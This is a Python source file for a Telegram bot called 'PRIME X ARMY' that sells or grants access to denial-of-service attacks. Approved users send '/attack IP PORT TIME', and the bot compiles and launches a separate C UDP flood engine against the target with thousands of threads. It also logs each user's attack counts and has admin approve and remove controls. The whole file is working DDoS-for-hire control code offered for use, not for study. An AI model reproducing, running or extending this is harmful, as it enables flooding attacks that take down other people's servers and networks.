#!/usr/bin/env python3
"""
🔥 PRIME X ARMY TELEGRAM BOT + C ATTACK ENGINE 🔥
"""

import telebot
import subprocess
import threading
import time
import os
import json
import signal
from datetime import datetime

# ============================================
# CONFIGURATION
# ============================================

BOT_TOKEN = "12345"
ADMIN_ID = 0000000
ADMIN_USERNAME = "PRIME_X_ARMY"
CHANNEL_LINK = "https://t.me/PrimeXArmy111"
CHANNEL_USERNAME = "@PrimeXArmy111"

MAX_DURATION = 300
DEFAULT_THREADS = 10000
USERS_FILE = "primex_users.json"

# ============================================
# DATA
# ============================================

def load_users():
    try:
        with open(USERS_FILE, 'r') as f:
            return json.load(f)
    except:
        return {'approved': [ADMIN_ID], 'stats': {}}

def save_users(users):
    with open(USERS_FILE, 'w') as f:
        json.dump(users, f, indent=2)

users = load_users()
approved_users = set(users.get('approved', []))
user_stats = users.get('stats', {})

def is_admin(user_id): return user_id == ADMIN_ID
def is_approved(user_id): return is_admin(user_id) or user_id in approved_users

def approve_user(user_id):
    approved_users.add(user_id)
    users['approved'] = list(approved_users)
    save_users(users)

def remove_user(user_id):
    approved_users.discard(user_id)
    users['approved'] = list(approved_users)
    save_users(users)

def update_stats(user_id, ip, port, duration):
    uid = str(user_id)
    if uid not in user_stats:
        user_stats[uid] = {'total': 0, 'today': 0, 'last_reset': datetime.now().strftime('%Y-%m-%d')}
    if user_stats[uid]['last_reset'] != datetime.now().strftime('%Y-%m-%d'):
        user_stats[uid]['today'] = 0
        user_stats[uid]['last_reset'] = datetime.now().strftime('%Y-%m-%d')
    user_stats[uid]['total'] += 1
    user_stats[uid]['today'] += 1
    users['stats'] = user_stats
    save_users(users)

# ============================================
# ATTACK ENGINE
# ============================================

attack_process = None

def compile_engine():
    if not os.path.exists("./attack"):
        os.system("gcc -o attack attack.c -lpthread -O3")
        os.system("chmod +x attack")

def start_attack(ip, port, duration, threads):
    global attack_process
    if attack_process:
        stop_attack()
    compile_engine()
    cmd = f"./attack {ip} {port} {duration} {threads}"
    attack_process = subprocess.Popen(cmd, shell=True, preexec_fn=os.setsid)
    return True

def stop_attack():
    global attack_process
    if attack_process:
        try:
            os.killpg(os.getpgid(attack_process.pid), signal.SIGTERM)
        except:
            pass
        attack_process = None
    return True

def is_attack_running():
    if attack_process:
        try:
            os.kill(attack_process.pid, 0)
            return True
        except:
            pass
    return False

# ============================================
# TELEGRAM BOT
# ============================================

bot = telebot.TeleBot(BOT_TOKEN)

def main_menu(user_id):
    markup = telebot.types.InlineKeyboardMarkup(row_width=2)
    buttons = [
        telebot.types.InlineKeyboardButton("🚀 ATTACK", callback_data="attack"),
        telebot.types.InlineKeyboardButton("📊 STATS", callback_data="stats"),
        telebot.types.InlineKeyboardButton("👤 PROFILE", callback_data="profile"),
        telebot.types.InlineKeyboardButton("📢 CHANNEL", callback_data="channel"),
        telebot.types.InlineKeyboardButton("❓ HELP", callback_data="help")
    ]
    if is_admin(user_id):
        buttons.append(telebot.types.InlineKeyboardButton("🔐 ADMIN", callback_data="admin"))
    markup.add(*buttons)
    return markup

def admin_menu():
    markup = telebot.types.InlineKeyboardMarkup(row_width=2)
    markup.add(
        telebot.types.InlineKeyboardButton("👥 USERS", callback_data="admin_users"),
        telebot.types.InlineKeyboardButton("✅ APPROVE", callback_data="admin_approve"),
        telebot.types.InlineKeyboardButton("❌ REMOVE", callback_data="admin_remove"),
        telebot.types.InlineKeyboardButton("🔙 BACK", callback_data="menu")
    )
    return markup

@bot.message_handler(commands=['start'])
def cmd_start(message):
    user_id = message.from_user.id
    username = message.from_user.username or message.from_user.first_name
    welcome = f"""🔥 *PRIME X ARMY v1.0*

👋 Welcome, @{username}!

💥 *FEATURES:*
├ C++ UDP Attack Engine
├ 100,000 Threads Support
├ Real-time Statistics
├ User Approval System

📢 {CHANNEL_USERNAME}
👤 @{ADMIN_USERNAME}"""
    bot.reply_to(message, welcome, parse_mode="Markdown", reply_markup=main_menu(user_id))

@bot.message_handler(commands=['attack'])
def cmd_attack(message):
    user_id = message.from_user.id
    if not is_approved(user_id):
        bot.reply_to(message, f"❌ *NOT APPROVED*\nContact @{ADMIN_USERNAME}", parse_mode="Markdown")
        return
    if is_attack_running():
        bot.reply_to(message, "⚠️ *Attack already running!*\nUse /stop", parse_mode="Markdown")
        return
    try:
        args = message.text.split()
        if len(args) < 4:
            bot.reply_to(message, "❌ *USAGE:* `/attack IP PORT TIME`\nExample: `/attack 1.1.1.1 80 60`", parse_mode="Markdown")
            return
        ip, port, duration = args[1], int(args[2]), int(args[3])
        threads = int(args[4]) if len(args) > 4 else DEFAULT_THREADS
        if duration > MAX_DURATION:
            bot.reply_to(message, f"❌ Max duration {MAX_DURATION}s", parse_mode="Markdown")
            return
        start_attack(ip, port, duration, threads)
        update_stats(user_id, ip, port, duration)
        bot.reply_to(message, f"🚀 *ATTACK STARTED*\n🎯 `{ip}:{port}`\n⏱ {duration}s\n🧵 {threads} threads", parse_mode="Markdown")
    except Exception as e:
        bot.reply_to(message, f"❌ Error: {str(e)}")

@bot.message_handler(commands=['stop'])
def cmd_stop(message):
    if is_attack_running():
        stop_attack()
        bot.reply_to(message, "🛑 *Attack stopped*", parse_mode="Markdown")
    else:
        bot.reply_to(message, "ℹ️ No active attack")

@bot.message_handler(commands=['stats'])
def cmd_stats(message):
    bot.reply_to(message, f"📊 *STATS*\n├ Status: 🟢 Online\n├ Attack: {'🔴 Active' if is_attack_running() else '🟢 Idle'}\n├ Max Duration: {MAX_DURATION}s\n└ Engine: C++", parse_mode="Markdown")

@bot.message_handler(commands=['profile'])
def cmd_profile(message):
    user_id = message.from_user.id
    status = "👑 ADMIN" if is_admin(user_id) else ("✅ APPROVED" if is_approved(user_id) else "⏳ PENDING")
    stats = user_stats.get(str(user_id), {'total': 0, 'today': 0})
    bot.reply_to(message, f"👤 *PROFILE*\n├ Status: {status}\n├ Total Attacks: {stats['total']}\n└ Today: {stats['today']}", parse_mode="Markdown")

@bot.message_handler(commands=['users'])
def cmd_users(message):
    if not is_admin(message.from_user.id):
        bot.reply_to(message, "❌ Admin only!")
        return
    approved_list = [uid for uid in approved_users if uid != ADMIN_ID]
    bot.reply_to(message, f"👥 *USERS*\nTotal: {len(approved_list)}", parse_mode="Markdown")

@bot.message_handler(commands=['approve'])
def cmd_approve(message):
    if not is_admin(message.from_user.id):
        bot.reply_to(message, "❌ Admin only!")
        return
    try:
        uid = int(message.text.split()[1])
        approve_user(uid)
        bot.reply_to(message, f"✅ User `{uid}` approved!", parse_mode="Markdown")
    except:
        bot.reply_to(message, "Usage: `/approve USER_ID`", parse_mode="Markdown")

@bot.message_handler(commands=['remove'])
def cmd_remove(message):
    if not is_admin(message.from_user.id):
        bot.reply_to(message, "❌ Admin only!")
        return
    try:
        uid = int(message.text.split()[1])
        if uid == ADMIN_ID:
            bot.reply_to(message, "❌ Cannot remove admin!")
            return
        remove_user(uid)
        bot.reply_to(message, f"❌ User `{uid}` removed!", parse_mode="Markdown")
    except:
        bot.reply_to(message, "Usage: `/remove USER_ID`", parse_mode="Markdown")

@bot.callback_query_handler(func=lambda call: True)
def handle_callback(call):
    user_id = call.from_user.id
    data = call.data
    if data == "attack":
        bot.send_message(call.message.chat.id, "🚀 Send: `/attack IP PORT TIME`", parse_mode="Markdown")
    elif data == "stats":
        bot.edit_message_text(f"📊 *STATS*\n├ Status: 🟢 Online\n├ Attack: {'🔴 Active' if is_attack_running() else '🟢 Idle'}", call.message.chat.id, call.message.message_id, parse_mode="Markdown")
    elif data == "profile":
        status = "👑 ADMIN" if is_admin(user_id) else ("✅ APPROVED" if is_approved(user_id) else "⏳ PENDING")
        stats = user_stats.get(str(user_id), {'total': 0, 'today': 0})
        bot.edit_message_text(f"👤 *PROFILE*\nStatus: {status}\nTotal: {stats['total']}\nToday: {stats['today']}", call.message.chat.id, call.message.message_id, parse_mode="Markdown")
    elif data == "channel":
        bot.edit_message_text(f"📢 *CHANNEL*\n{CHANNEL_LINK}", call.message.chat.id, call.message.message_id, parse_mode="Markdown")
    elif data == "help":
        bot.edit_message_text("📚 *COMMANDS*\n/attack IP PORT TIME\n/stop\n/stats\n/profile\n/users\n/approve\n/remove", call.message.chat.id, call.message.message_id, parse_mode="Markdown")
    elif data == "admin" and is_admin(user_id):
        bot.edit_message_text("🔐 *ADMIN PANEL*", call.message.chat.id, call.message.message_id, reply_markup=admin_menu())
    elif data == "admin_users" and is_admin(user_id):
        approved_list = [uid for uid in approved_users if uid != ADMIN_ID]
        bot.send_message(call.message.chat.id, f"👥 *USERS*\nTotal: {len(approved_list)}", parse_mode="Markdown")
    elif data == "admin_approve" and is_admin(user_id):
        bot.send_message(call.message.chat.id, "✅ Send: `/approve USER_ID`", parse_mode="Markdown")
    elif data == "admin_remove" and is_admin(user_id):
        bot.send_message(call.message.chat.id, "❌ Send: `/remove USER_ID`", parse_mode="Markdown")
    elif data == "menu":
        bot.edit_message_text("🔥 *PRIME X ARMY*", call.message.chat.id, call.message.message_id, reply_markup=main_menu(user_id))
    bot.answer_callback_query(call.id)

# ============================================
# MAIN
# ============================================

if __name__ == "__main__":
    print("\n╔════════════════════════════════════════════════════════════╗")
    print("║              🔥 PRIME X ARMY BOT 🔥                        ║")
    print("║              Telegram + C Attack Engine                    ║")
    print("╚════════════════════════════════════════════════════════════╝\n")
    compile_engine()
    print("✅ Bot started!\n")
    bot.infinity_polling()